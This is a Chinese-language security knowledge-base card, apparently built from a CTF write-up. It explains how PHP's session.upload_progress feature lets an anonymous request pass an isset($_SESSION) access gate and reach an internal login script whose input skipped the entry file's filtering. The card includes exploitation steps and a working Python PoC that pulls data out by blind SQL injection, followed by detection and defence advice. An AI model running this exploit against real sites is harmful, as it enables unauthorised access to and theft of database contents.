---
id: web-generic-auth-php-session-upload-progress-isset-gate-bypass
title: PHP session.upload_progress 自动建会话绕过 isset($_SESSION) 门禁：直连内部脚本跳过入口过滤实现 SQL 注入
type: scenario
domain: web
path: web/generic/auth
technique: php-session-upload-progress-session-existence-gate-bypass
tags:
- php
- session
- session-upload-progress
- auth-bypass
- access-control
- sql-injection
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V914
  verified_at: '2026-11-17T17:26:19+08:00'
  notes: 已对照原文与20张图核对：Baby_SQL 源码截图确认 index.php 对 GET/POST/SESSION/REQUEST 全量 addslashes、login.php 以 !isset($_SESSION) 拦截直连；exp 请求 templates/login.php 携带 PHP_SESSION_UPLOAD_PROGRESS 与 PHPSESSID，图17 显示盲注跑出 flag{51b0926-...}，链真实打通。图3/12 确认 upload_progress 默认开启及 sess_whoami 内容可控，isset($_SESSION) 绕过机制成立。dedup top 候选（upload_progress+LFI 条件竞争、session handler mismatch）均为不同 sink/不同最终危害，非同一链。原文仅给环境版本 PHP 7.4.3，未设 affected_versions 正确。PoC 为按原文 exp 改写的通用版，oracle 判据与原文一致。未验证点：靶场未复跑。
url: /docs/web/generic/auth/web-generic-auth-php-session-upload-progress-isset-gate-bypass/
draft: false
kb_aliases:
- session.upload_progress 绕过 isset($_SESSION)
- PHP_SESSION_UPLOAD_PROGRESS 伪造会话存在
- upload progress 自动创建会话绕过直接访问检查
- 直连内部脚本跳过入口过滤 SQL 注入
---

## 一句话结论

PHP 默认开启 `session.upload_progress.enabled`，任意匿名用户在 multipart 请求中携带 `PHP_SESSION_UPLOAD_PROGRESS` 字段时，PHP 会在脚本执行前自动启动会话并写入进度数据，使 `isset($_SESSION)` 为真；应用若用“会话是否存在”而不是“会话中是否有登录身份”来拦截内部脚本的直接访问，攻击者即可免费获得一个合法会话，绕过入口文件的统一过滤，直接请求内部脚本（如把参数拼进 SQL 的登录页）实施注入。

## 原理

- PHP ≥ 5.4 的 Session 上传进度特性：当 `session.upload_progress.enabled=On`（默认）且请求是 multipart 上传，并带有与 `session.upload_progress.name`（默认 `PHP_SESSION_UPLOAD_PROGRESS`）同名的 POST 字段时，PHP 的 multipart 处理器会**在业务脚本执行前自动启动会话**，把进度数组写入 `$_SESSION[upload_progress_<字段值>]`（含 start_time、content_length、files 等，文件名等子字段也由请求控制）。
- 也就是说，即使应用代码从未调用 `session_start()`、用户从未登录，只要发送这样一个上传请求，本次请求内 `$_SESSION` 就已被初始化（非空数组）。`session.use_strict_mode` 默认为 0，攻击者还可自定义 `PHPSESSID`，让会话 ID 固定、便于后续请求复用。
- 很多应用把 `!isset($_SESSION) AND die("Direct access ...")` 当作“禁止直接访问内部脚本”的门禁，依赖入口文件 `session_start()` 后会话才存在。该检查只验证会话**存在性**而非登录态，upload_progress 恰好能在不经过入口文件的情况下满足它，因此门禁形同虚设。
- 一旦能直连内部脚本，就跳过了入口文件的统一输入过滤（如对所有 GET/POST/SESSION/REQUEST 值做 `addslashes`）。内部脚本若直接把 `$_GET`/`$_POST` 拼进 SQL、命令、模板等 sink，注入即成立。
- 边界：该技巧只能满足“会话存在/非空”类检查（`isset($_SESSION)`、`empty($_SESSION)` 为假等），**不能**伪造 `$_SESSION['username']` 之类的具体键值——进度数据的键固定带 `session.upload_progress.prefix` 前缀，且值结构固定，除非应用恰好检查该前缀键。需要伪造具体键值时，应改用可写会话文件的手段（见关联卡）。

## 触发条件

- 目标为 PHP，`session.upload_progress.enabled=On`（默认开启）。
- 存在可被直接 HTTP 访问的内部脚本（模板目录、`templates/login.php`、`includes/*.php` 等未被 Web 服务器拒绝）。
- 内部脚本用会话存在性检查（如 `!isset($_SESSION) AND die(...)`）而非登录态/权限检查作为访问门禁。
- 入口文件对参数做了统一过滤（如 `addslashes`、WAF 规则），而内部脚本直接使用原始参数；或内部脚本本身缺少入口文件提供的鉴权。
- 注入点无需回显亦可（布尔/时间盲注）。

## 利用步骤

1. 阅读源码或探测确认：入口文件 `session_start()` 并统一过滤参数；内部脚本被直接访问时以 `isset($_SESSION)` 判断是否放行；Web 服务器未禁止直接访问该脚本目录。
2. 向内部脚本发送 multipart 请求：POST 字段 `PHP_SESSION_UPLOAD_PROGRESS=<任意值>`，附带一个任意文件，Cookie 固定 `PHPSESSID=<自定义 ID>`。PHP 自动建会话，`isset($_SESSION)` 通过，脚本不再输出拒绝信息。
3. 在同一请求的查询串/表单中放入本应被入口过滤的注入 payload（如 `username=test" or (ascii(substr((select secret from flag_tbl),1,1))>64)#`），观察脚本行为（登录成功的跳转、错误页差异等）建立布尔 oracle。
4. 用二分法逐字符提取数据；每轮请求都重新携带 upload_progress 字段以维持会话存在。
5. 视目标把 sink 换成命令注入、模板注入等入口文件原本会过滤的参数点。

## PoC

```python
import io, requests

BASE = 'http://target/templates/login.php'   # 可直连且用 isset($_SESSION) 门禁的内部脚本
SESSID = 'attacker'
PAYLOAD = 'test" or (ascii(substr((select secret from flag_tbl),{pos},1))>{mid})#'

def oracle(pos, mid):
    r = requests.post(BASE,
        params={'username': PAYLOAD.format(pos=pos, mid=mid), 'password': 'x'},
        data={'PHP_SESSION_UPLOAD_PROGRESS': 'x'},
        files={'file': ('x.txt', io.BytesIO(b'a' * 1024 * 50))},
        cookies={'PHPSESSID': SESSID})
    return 'meta' in r.text   # 登录成功跳转页含 meta refresh 即为真

flag = ''
for pos in range(1, 200):
    lo, hi = 32, 128
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(pos, mid):
            lo = mid + 1
        else:
            hi = mid
    if lo in (32, 127):
        break
    flag += chr(lo)
print(flag)
```

说明：结构与目标无关的部分为占位（脚本路径、注入点、oracle 判据需按目标调整）；仅用于授权测试。

## 变体与关联

- 变体：门禁为 `empty($_SESSION)`/`count($_SESSION)==0` 时同样被绕过，因为进度数组非空。
- 变体：会话建立后配合任意文件读取/包含，把会话文件当 payload 载体（`upload_progress_` 键值可控），见 [[web-php-file-inclusion-session-upload-progress-lfi-shell]]。
- 变体：需要伪造具体会话键值（`admin=1` 等）时，改走会话文件任意写入 [[web-generic-auth-php-session-file-write-forge]]，或读取现成会话文件劫持 [[web-generic-auth-php-session-file-read-hijack-admin]]。
- 关联：[[web-php-file-inclusion-session-poisoning-sess-file]]（应用自身把输入写入 `$_SESSION` 的会话投毒）；本卡核心是“门禁只查会话存在性”这一访问控制缺陷，upload_progress 只是免费拿到会话的手段。
- 边界：内部脚本被 Web 服务器正确隔离、门禁检查具体会话键或登录时间戳、`session.upload_progress.enabled=Off` 时链不成立。

## 检测与防御

- 检测：访问日志中出现对模板/包含目录脚本（如 `/templates/login.php`）的直接请求，且为 multipart、带 `PHP_SESSION_UPLOAD_PROGRESS` 字段；同一 `PHPSESSID` 高频重复上传小文件并伴随注入特征参数。
- 检测：内部脚本请求的响应码/长度分布异常（盲注二分法产生的规律性差异）；SQL 报错日志中出现本应被入口过滤的引号/注释符。
- 防御：访问门禁改为校验登录后才写入的会话键（如 `$_SESSION['uid']`）并对该键做强类型检查；用常量守卫（入口文件 `define('IN_APP',1)`，内部脚本 `defined('IN_APP') or die`）代替会话存在性检查。
- 防御：在 Web 服务器层拒绝直接访问模板/包含目录（`location ~ ^/(templates|includes)/ { deny all; }`）；无需上传进度条时关闭 `session.upload_progress.enabled`；设置 `session.use_strict_mode=1`；根本修复 sink 处的注入（预处理语句/参数化），不依赖入口过滤。
